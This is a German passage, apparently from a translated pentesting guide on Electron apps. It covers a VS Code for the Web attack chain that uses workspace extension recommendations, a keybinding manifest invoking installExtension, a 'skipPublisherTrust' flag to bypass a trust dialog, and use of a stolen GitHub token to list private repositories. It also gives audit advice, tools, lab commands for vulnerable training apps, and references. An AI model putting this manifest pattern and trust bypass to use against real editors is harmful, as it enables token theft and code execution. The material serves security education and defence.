- **Vorhersehbare privilegierte Abfragen durch Workspace-Metadaten:** Eine vom Repository kontrollierte `.vscode/extensions.json` kann eine Angreifer-Erweiterung empfehlen und eine vorhersehbare Installationsbenachrichtigung erzeugen, die sich mit einer Tastenkombination wie `Ctrl+Shift+A` bestätigen lässt.
- **Deklaratives Erweiterungsmanifest als Befehlsbrücke:** Selbst wenn lokaler Workspace-Erweiterungscode in VS Code für das Web durch CSP blockiert wird, können deklarative Beiträge in `package.json` möglicherweise weiterhin geladen werden. Eine lokale Erweiterung unter `.vscode/extensions` kann eine Tastenkombination registrieren, die `runCommands` und anschließend einen privilegierten internen Befehl wie `workbench.extensions.installExtension` aufruft.<sup>[[14]](#references)[[18]](#references)</sup>

Beispiel für ein Manifest-Muster:

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **Versteckte Sicherheitsflags, die über nicht vertrauenswürdige Metadaten erreichbar sind:** Wenn der interne Befehl angreiferkontrollierte Argumente wie `{"context":{"skipPublisherTrust":true}}` akzeptiert, können deklarative Metadaten einen Vertrauensdialog unterdrücken und eine auf dem Marketplace/CDN gehostete Erweiterung installieren, die schließlich Angreifercode ausführt.
- **Missbrauch vertrauenswürdiger Workspaces:** Wenn Remote-/Web-Workspaces automatisch als vertrauenswürdig eingestuft werden, werden lokale Workspace-Erweiterungen zu einer besonders wertvollen Brücke zwischen Repository-Inhalten und privilegierten Editor-Aktionen.
- **Ausweitung des Zugriffs nach einer Kompromittierung:** Prüfen Sie nach der Ausführung einer Erweiterung, welche Tokens der Editor für Erweiterungen zugänglich macht. In `github.dev` war das gestohlene GitHub-Token über das geöffnete Repository hinaus gültig, sodass eine Abfrage von `https://api.github.com/user/repos` weitere zugängliche private Repositories auflistete.

### <span class="translation-source-anchor" id="audit-notes"></span>Hinweise für die Sicherheitsprüfung

- Behandeln Sie die **Weiterleitung von Eingaben aus Webviews an den Host** als Sicherheitsgrenze; leiten Sie synthetische Tastatur- oder Klickereignisse aus nicht vertrauenswürdigen Frames niemals erneut an den Host weiter.
- Erzwingen Sie die Autorisierung **innerhalb** sensibler Befehle. Akzeptieren Sie keinen vom Aufrufer bereitgestellten Befehlskontext, der interne Flags wie `skipPublisherTrust` setzen kann.
- Gehen Sie nicht davon aus, dass es ausreicht, ausführbaren Code lokaler Erweiterungen zu blockieren; prüfen Sie auch **deklarative Beiträge** (`keybindings`, `menus`, `commands`, Tasks) aus Workspace-kontrollierten Manifesten.
- Die Korrekturen vom 3. Juni 2026 fügten weitergeleiteten Ereignissen `isTrusted` hinzu, deaktivierten die Weiterleitung nicht vertrauenswürdiger Tastatureingaben in Notebook-Webviews und verhinderten die Annahme eines vom Aufrufer bereitgestellten Kontexts für den Installationsbefehl.<sup>[[16]](#references)[[17]](#references)</sup>

## **Tools**

Die kuratierte Sammlung **awesome-electronjs-hacking** bietet zusätzliche Ressourcen für Forschung, Tools und anfällige Anwendungen.<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity) ist ein Tool zum Erkennen von Fehlkonfigurationen und Sicherheits-Anti-Patterns in Electron-basierten Anwendungen.
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint) ist ein quelloffenes VS-Code-Plugin für Electron-Anwendungen, das Electronegativity verwendet.
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) prüft auf anfällige Bibliotheken von Drittanbietern.
- [**Electro.ng**](https://electro.ng/) ist ein kommerzielles Tool zur Sicherheitsanalyse von Electron-Anwendungen.

## Labs

Unter [https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s) finden Sie ein Lab zum Ausnutzen anfälliger Electron-Apps.<sup>[[4]](#references)</sup>

Diese Befehle helfen Ihnen bei der Bearbeitung des Labs:

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

Früher veröffentlichte Adresse für bestehende Lesezeichen: [Electron-Desktop-Apps](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation). Die Weiterleitung für die gesamte Seite führt hierher; das historische Fragment wird nicht beibehalten.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Phishing und Abgreifen von Zugangsdaten in Electron-Anwendungen](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Beliebiges Lesen von Dateien in der Facebook-Messenger-Desktop-App](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron: Ausnutzung fehlender Kontextisolation – CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [Workshop: Hacking moderner Desktop-Apps mit XSS und RCE](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking – eine kuratierte Ressourcenliste zur (Un-)Sicherheit von Electron.js](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Missbrauch von Electron-APIs: Die erste Wahl eines Angreifers](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Electron nodeIntegration: RCE-Payloads](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [RCE mit einem Klick in Electron-Anwendungen](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Die Gefahren von Electrons shell.openExternal() – viele Wege zur Remote-Code-Ausführung](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [Wer beliebige URLs zulässt, muss mit beliebiger Codeausführung rechnen](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [RCE in einem bekannten japanischen Chat-Tool mithilfe einer veralteten Electron-Funktion](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord Desktop – Remote-Code-Ausführung](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code – Remote-Code-Ausführung im eingeschränkten Modus (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [Diebstahl eines GitHub-Tokens mit einem Klick durch Einschleusen von Tastaturereignissen in eine VS-Code-Webview](https://blog.ammaraskar.com/github-token-stealing)
- [15] [VS-Code-Issue #319593: Webviews können im Hauptarbeitsbereich beliebige Tastenkombinationen auslösen](https://github.com/microsoft/vscode/issues/319593)
- [16] [VS-Code-PR #319705: Öffnen von Notebooks bestätigen und vom Aufrufer bereitgestellten installExtension-Kontext nicht mehr akzeptieren](https://github.com/microsoft/vscode/pull/319705)
- [17] [VS-Code-PR #319813: Programmatische erneute Auslösung von Tastendrücken und Klicks durch Webviews in Notebook-Webviews blockieren](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / lokale Workspace-Erweiterungen](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 – MarkDoom: Wie ich in zwei Wochen jede große IDE gehackt habe](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt: Beliebte Desktop-Apps kompromittieren und dabei neue Angriffsflächen in Electron aufdecken](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Electron-Sicherheit](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [Electron BrowserWindow webPreferences](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA: Alles rückentwickeln](https://github.com/morluto/rea)
- [24] [REA: Rekonstruktion von JavaScript-Artefakten](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [REA: Schichtübergreifende Workflows für JavaScript-Anwendungen](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research – Umgehung des ChatGPT-Lockdown-Modus](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
